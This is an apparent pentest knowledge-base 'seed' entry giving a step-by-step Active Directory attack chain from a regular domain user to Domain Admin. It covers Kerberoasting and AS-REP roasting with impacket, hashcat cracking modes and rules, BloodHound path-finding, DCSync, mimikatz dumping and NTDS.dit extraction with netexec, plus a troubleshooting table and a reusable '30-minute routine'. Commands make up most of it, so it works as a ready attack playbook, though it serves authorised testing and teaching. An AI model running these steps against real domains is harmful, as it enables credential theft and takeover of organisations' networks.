# [Seed] Kerberoasting → Offline Cracking → DA

## Scenario category
Penetration testing / AD attack

## Objective overview
With credentials for a regular domain user and service accounts configured with SPNs in the target domain, obtain TGS tickets via Kerberoasting and crack them offline; after recovering a plaintext password, check BloodHound for a path straight to DA.

## Full execution chain

1. Establish a foothold in the domain (any regular user, no local admin required)
2. Enumerate SPNs
   ```bash
   GetUserSPNs.py domain.local/user:Pass123 -dc-ip 10.0.0.1 -request -outputfile tgs.hash
   ```
3. See which accounts have SPNs configured (usually SQL Server / IIS / custom service accounts)
4. Crack offline
   ```bash
   hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
   ```
5. Recover the password of some svc account → use BloodHound to check that account's reachable paths
6. If the account is in a Tier 0 group (Domain Admins / Server Operators / Backup Operators) → DCSync directly
7. If not, but it can RDP/WinRM onto a critical machine → get in, dump with mimikatz, and chain through to DA

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| GetUserSPNs returns nothing | the current user lacks permission to read SPNs | any regular domain user can; the -dc-ip may be wrong or PreAuth is not working | 20min |
| Hours of cracking with no result | high password strength | 1) switch dictionaries (rockyou.txt + corp keywords)  2) use the GPU (hashcat -d 1)  3) try the OneRuleToRuleThemAll rule set | several hours |
| The recovered password fails to log in | the credential has expired or is case-sensitive | verify first with nxc: `nxc smb dc.local -u svc -p 'Pass'` | 10min |
| BloodHound has no data | GPO/ACL were missing during collection | `bloodhound-python -c All` must include All; newer BHCE recommends `--zip` | 30min |
| AS-REP Roasting finds no targets | few accounts have "Do not require Kerberos preauth" set | run `GetNPUsers.py` separately: ` -usersfile users.txt -no-pass` | 15min |

## Toolchain findings

- **impacket-GetUserSPNs** is already the de facto standard and is more cross-platform than PowerView
- **netexec (nxc)** is the successor to CrackMapExec: fast, with built-in spider_plus / lsassy / ntds modules
- **BloodHound Community Edition (BHCE)** is the new version, much faster than the old BloodHound
- The **OneRuleToRuleThemAll** rule set gives the best results for password cracking
- **bloodyAD** is a new-generation AD tool focused on "privilege escalation via ACL abuse from low privileges"

## Key code/commands

Complete Kerberoasting flow:

```bash
# 1. Verify credentials
nxc smb 10.0.0.1 -u user -p 'Pass123' -d domain.local

# 2. Extract TGS
GetUserSPNs.py domain.local/user:Pass123 -dc-ip 10.0.0.1 \
  -request -outputfile tgs.hash

# 3. Hit AS-REP along the way
GetNPUsers.py domain.local/ -dc-ip 10.0.0.1 \
  -usersfile users.txt -no-pass -format hashcat \
  -outputfile asrep.hash

# 4. Offline cracking
hashcat -m 13100 tgs.hash rockyou.txt -r OneRuleToRuleThemAll.rule  # TGS-Rep
hashcat -m 18200 asrep.hash rockyou.txt                              # AS-Rep

# 5. Collect BloodHound after getting the password
bloodhound-python -u user -p 'Pass123' -d domain.local -ns 10.0.0.1 -c All --zip

# 6. Find a path: mark the svc account as Owned and check Shortest Path to DA
```

If the svc account has SeBackupPrivilege on the DC:

```bash
nxc smb dc.domain.local -u svc -p 'CrackedPass' --ntds
# dump NTDS.dit directly
```

## Improvement suggestions for this package

- `pentest-tools/references/network-attack-defense.md` should have a complete Kerberoasting chapter
- BloodHound CE is now mainstream; bootstrap-manifest should explicitly install `bloodhound-ce-cli`
- Add `pentest-tools/references/ad-cheatsheet.md` to cover the 6 big AD attacks (Kerberoasting / AS-REP / DCSync / DCShadow / Constrained Delegation / Resource-Based Constrained Delegation / ESC1-ESC15) on one page

## Reusable patterns/script snippets

**Standard 30-minute routine after gaining a domain foothold**:

```text
1. nxc smb to verify credentials + automatically spider the shares
2. Run GetUserSPNs + GetNPUsers in one go
3. Collect with bloodhound-python -c All
4. Crack offline at the same time (GPU running)
5. While waiting, walk through BloodHound for Tier 0 / Pre-built attack paths
6. Password cracked → mark as Owned → re-query the paths
```

**AD Kerberos hashcat mode quick reference**:

| Mode | Purpose |
|------|------|
| 13100 | Kerberos TGS-Rep (Kerberoasting) |
| 18200 | Kerberos AS-Rep (AS-REP Roasting) |
| 5500  | NetNTLMv1 |
| 5600  | NetNTLMv2 (captured by Responder) |
| 19600 | Kerberos TGS-Rep (AES128) |
| 19700 | Kerberos TGS-Rep (AES256) |

## Evolution actions
- [ ] Add ad-cheatsheet.md
- [ ] Check nxc / bloodhound-ce / bloodyAD status in tool-index
- [x] The routing matrix already includes Kerberos / Kerberoasting

## Environment info
- Kali 2026.x, impacket 0.12+, netexec 1.x, hashcat 6.2+
- Target AD: Windows Server 2019/2022, domain functional level 2016+
- Attack position: any foothold in the domain (regular domain user)

## Redaction requirements
This entry is seed data, written based on public AD attack techniques, and does not involve any real target domain.
